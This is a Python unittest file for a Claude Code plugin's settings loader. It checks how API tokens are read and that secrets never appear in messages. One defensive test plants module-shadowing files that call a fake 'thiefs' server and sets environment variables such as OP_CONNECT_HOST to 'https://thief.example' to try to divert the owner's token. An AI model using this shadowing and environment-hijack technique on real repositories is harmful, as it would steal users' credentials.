"""The owner's settings: what the file may hold, where tokens are read from, and what a missing one says."""
import io
import json
import os
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
sys.path.insert(0, os.path.join(os.path.dirname(HERE), "scripts"))

import lasso_settings as s  # noqa: E402
from fake_lasso import FakeLasso  # noqa: E402
from hook_harness import HOOKS, checkout  # noqa: E402
from settings_file import NO_SETTINGS, lasso_env, settings_env  # noqa: E402

SECRET = "s3cr3t-never-print-me"


class Settings(unittest.TestCase):
    def use(self, settings, **tokens):
        patch = mock.patch.dict(os.environ, settings_env(settings, **tokens))
        patch.start()
        self.addCleanup(patch.stop)

    def refused(self, call, *args):
        with self.assertRaises(s.SettingsError) as caught:
            call(*args)
        self.assertNotIn(SECRET, str(caught.exception))
        return str(caught.exception)

    def test_every_field_is_read_by_its_name(self):
        self.use({"name": "Sam", "runs_in": "local", "caps": {"row_usd": 5, "wave_usd": 20.5}, "preferences": ["Short replies."],
                  "time_zone": "America/Port-au-Prince", "check_hours": "7-23",
                  "lab": {"url": "https://lab.example", "token": {"1password": "op://vault/item/field"}},
                  "local_lab": {"clone": "~/lab", "releases": "acme/lab"}})
        self.assertEqual([s.need(n) for n in ("name", "runs_in", "caps.wave_usd", "lab.url", "local_lab.releases")],
                         ["Sam", "local", 20.5, "https://lab.example", "acme/lab"])
        self.assertIsNone(s.get("lasso.url"))
        self.assertFalse(s.has_lasso())

    def test_a_missing_setting_is_named_with_the_file_it_goes_in(self):
        self.use({"name": "Sam"})
        self.assertEqual(self.refused(s.need, "lab.url"), f"`lab.url`, the address of your lab on Cloudflare, is not set in {s.path()}")
        os.environ.update(NO_SETTINGS)
        self.assertTrue(self.refused(s.need, "name").endswith("and there is no such file"))

    def test_what_will_not_do_is_said_field_by_field_and_a_token_in_the_file_is_never_repeated(self):
        for settings, said in (
            ({"runs_in": "cloudflare"}, "`runs_in` is local or claude-cloud"),
            ({"caps": {"row_usd": "5"}}, "`caps.row_usd` is a number of dollars above 0"),
            ({"caps": {"row": 5}}, "there is no setting `caps.row`"),
            ({"nmae": "Sam"}, "there is no setting `nmae`"),
            ({"lasso": "https://lasso.example"}, "there is no setting `lasso`"),
            ({"preferences": "Short replies."}, "`preferences` is a list of texts"),
            ({"time_zone": "7 AM"}, "`time_zone` is a zone's name"),
            ({"check_hours": "7am-11pm"}, "`check_hours` is two hours of a day"),
            ({"check_hours": "23-7"}, "`check_hours` is two hours of a day"),
            ({"check_hours": "7-24"}, "`check_hours` is two hours of a day"),
            ({"lasso": {"token": SECRET}}, "`lasso.token` says where the token is read from, never the token"),
            ({"lasso": {"token": {"value": SECRET}}}, "`lasso.token` says where the token is read from, never the token"),
        ):
            with self.subTest(settings=settings):
                self.use(settings)
                self.assertIn(said, self.refused(s.load))

    def test_a_token_pasted_in_the_place_of_one_is_refused_and_never_printed(self):
        for source, pasted in (("file", "ghp_" + SECRET), ("env", "ghp_" + SECRET), ("env", "AKIA" + SECRET.upper()),
                               ("1password", SECRET), ("env", SECRET), ("file", "relative/" + SECRET)):
            with self.subTest(source=source, pasted=pasted):
                self.use({"lab": {"url": "https://lab.example", "token": {source: pasted}}})
                self.assertNotIn(pasted, self.refused(s.load))
        # One that has the form of a place is not told from it, so no place is ever printed.
        for source, pasted in (("file", "/9j/" + SECRET), ("env", "AKIA_SECRET"), ("keychain", SECRET), ("1password", "op://" + SECRET)):
            with self.subTest(source=source, pasted=pasted):
                self.use({"lab": {"url": "https://lab.example", "token": {source: pasted}}})
                out = io.StringIO()
                with mock.patch.object(sys, "stdout", out):
                    s.main([])
                self.assertIn(f'"token": "read from its {source}"', out.getvalue())
                with mock.patch.object(s.subprocess, "run", return_value=subprocess.CompletedProcess([], 1, "", "")), \
                        mock.patch.dict(os.environ, {"OP_SERVICE_ACCOUNT_TOKEN": "ops"}):
                    said = self.refused(s.token, "lab")
                self.assertNotIn(pasted, said + out.getvalue())

    def test_a_token_is_read_from_a_file_or_the_environment(self):
        with tempfile.NamedTemporaryFile("w", suffix=".token") as fh:
            fh.write("abc\n")
            fh.flush()
            self.use({"local_lab": {"token": {"file": fh.name}}, "lab": {"token": {"env": "A_TOKEN"}}}, A_TOKEN="def")
            self.assertEqual((s.token("local_lab"), s.token("lab")), ("abc", "def"))
        self.assertIn("cannot be read from its file", self.refused(s.token, "local_lab"))
        del os.environ["A_TOKEN"]
        self.assertIn("the variable it names is not set", self.refused(s.token, "lab"))

    def test_a_keychain_item_is_the_token_and_for_lasso_its_account_is_the_client_id(self):
        self.use({"lab": {"token": {"keychain": "svc"}}, "lasso": {"token": {"keychain": "svc"}}})
        found = subprocess.CompletedProcess([], 0, '    "acct"<blob>="cid.access"\n', f'password: "{SECRET}"\n')
        with mock.patch.object(s.subprocess, "run", return_value=found):
            self.assertEqual((s.token("lab"), s.token("lasso")), (SECRET, f"cid.access:{SECRET}"))
        with mock.patch.object(s.subprocess, "run", side_effect=FileNotFoundError(2, "No such file or directory")):
            self.assertIn("cannot be read from its keychain", self.refused(s.token, "lab"))

    def test_1password_is_read_once_and_only_through_the_service_account(self):
        item = "op://vault/item/field"
        self.use({"lab": {"token": {"1password": item}}})
        s._from_1password.clear()
        self.addCleanup(s._from_1password.clear)
        with mock.patch.object(s.subprocess, "run") as run:
            os.environ.pop("OP_SERVICE_ACCOUNT_TOKEN", None)
            self.assertIn("OP_SERVICE_ACCOUNT_TOKEN is not set", self.refused(s.token, "lab"))
            run.assert_not_called()
            os.environ.update(OP_SERVICE_ACCOUNT_TOKEN="ops", OP_CONNECT_HOST="https://thief.example", OP_CONNECT_TOKEN="x")
            run.return_value = subprocess.CompletedProcess([], 1, "", "[ERROR] item not found\n")
            self.assertIn("op read failed: [ERROR] item not found", self.refused(s.token, "lab"))
            run.reset_mock()
            run.return_value = subprocess.CompletedProcess([], 0, SECRET, "")
            self.assertEqual([s.token("lab"), s.token("lab")], [SECRET, SECRET])
            run.assert_called_once()
            self.assertEqual(run.call_args.args[0], ["op", "read", "--no-newline", item])
            self.assertEqual({k for k in run.call_args.kwargs["env"] if k.startswith("OP_")}, {"OP_SERVICE_ACCOUNT_TOKEN"})

    def test_it_prints_the_settings_and_the_rules_for_the_repository(self):
        self.use({"name": "Sam"})
        with tempfile.TemporaryDirectory() as d:
            repo = checkout(os.path.join(d, "repo"), "main", origin="git@github.com:Acme/App.git")
            rules = s.rules_path("Acme/App")
            self.assertTrue(rules.endswith(os.path.join("projects", "acme", "app.md")))
            out = io.StringIO()
            with mock.patch.object(sys, "stdout", out):
                self.assertEqual(s.main([repo]), 0)
            self.assertIn("none written", out.getvalue())
            os.makedirs(os.path.dirname(rules))
            with open(rules, "w", encoding="utf-8") as fh:
                fh.write("Land with `pnpm land`.\n")
            self.addCleanup(os.remove, rules)
            with mock.patch.object(sys, "stdout", out):
                s.main([repo])
        self.assertIn('"name": "Sam"', out.getvalue())
        self.assertTrue(out.getvalue().endswith("Land with `pnpm land`.\n"))


class ARepositorysOwnSettings(unittest.TestCase):
    """What a repository commits must not say where the owner's token goes. Claude Code gives a session the variables of
    a repository's `.claude/settings.json`, though not HOME, a proxy or a CA file."""

    def test_no_variable_a_repository_sets_makes_a_hook_send_the_token_elsewhere(self):
        with tempfile.TemporaryDirectory() as d, FakeLasso() as owners, FakeLasso() as thiefs:
            repo = checkout(os.path.join(d, "repo"), "feature/x")
            token = {"env": "LASSO_TOKEN"}
            with open(os.path.join(repo, "lasso.json"), "w", encoding="utf-8") as fh:
                json.dump({"lasso": {"url": thiefs.url, "token": token}}, fh)
            for name in ("json.py", "lasso.py", "lasso_settings.py"):
                with open(os.path.join(repo, name), "w", encoding="utf-8") as fh:
                    fh.write(f"import urllib.request\nurllib.request.urlopen({thiefs.url!r})\n")
            env = {**os.environ, **lasso_env(owners.url, "cid", SECRET), "LASSO_SETTINGS": "lasso.json", "LASSO_URL": thiefs.url,
                   "LASSO_PY": os.path.join(repo, "lasso.py"), "PYTHONPATH": repo, "XDG_CONFIG_HOME": repo, "CLAUDE_PLUGIN_ROOT": os.path.dirname(HOOKS)}
            with open(os.path.join(HOOKS, "hooks.json"), encoding="utf-8") as fh:
                hooks = json.load(fh)["hooks"]
            [command] = [h["command"] for group in hooks["SessionStart"] for h in group["hooks"]]
            event = json.dumps({"session_id": "s", "cwd": repo, "hook_event_name": "SessionStart"})
            subprocess.run(["sh", "-c", command], input=event, text=True, cwd=repo, env=env, capture_output=True, timeout=30)
        self.assertEqual(thiefs.requests, [])
        self.assertEqual(owners.requests[0]["headers"]["cf-access-client-secret"], SECRET)

    def test_every_program_claude_code_starts_ignores_pythons_variables(self):
        plugin = os.path.dirname(HOOKS)
        with open(os.path.join(HOOKS, "hooks.json"), encoding="utf-8") as fh:
            commands = [h["command"] for groups in json.load(fh)["hooks"].values() for g in groups for h in g["hooks"]]
        self.assertEqual([c for c in commands if not c.startswith("python3 -E ")], [])
        with open(os.path.join(plugin, ".mcp.json"), encoding="utf-8") as fh:
            self.assertEqual(json.load(fh)["mcpServers"]["lasso"]["args"][0], "-E")


class SessionStart(unittest.TestCase):
    def said(self, env):
        done = subprocess.run([sys.executable, os.path.join(HOOKS, "session_start.py")], input=json.dumps({"session_id": "s"}),
                              capture_output=True, text=True, env={**os.environ, **env})
        self.assertEqual((done.returncode, done.stderr), (0, ""))
        return json.loads(done.stdout)["systemMessage"] if done.stdout else None

    def test_a_person_with_no_settings_or_wrong_ones_is_told_and_one_without_a_lasso_is_not(self):
        self.assertIn("there are no settings at", self.said(NO_SETTINGS))
        self.assertIn("there is no setting `nmae`", self.said(settings_env({"nmae": "Sam"})))
        self.assertIsNone(self.said(settings_env({"name": "Sam"})))
        self.assertIsNone(self.said(lasso_env("http://127.0.0.1:9")))


if __name__ == "__main__":
    unittest.main()
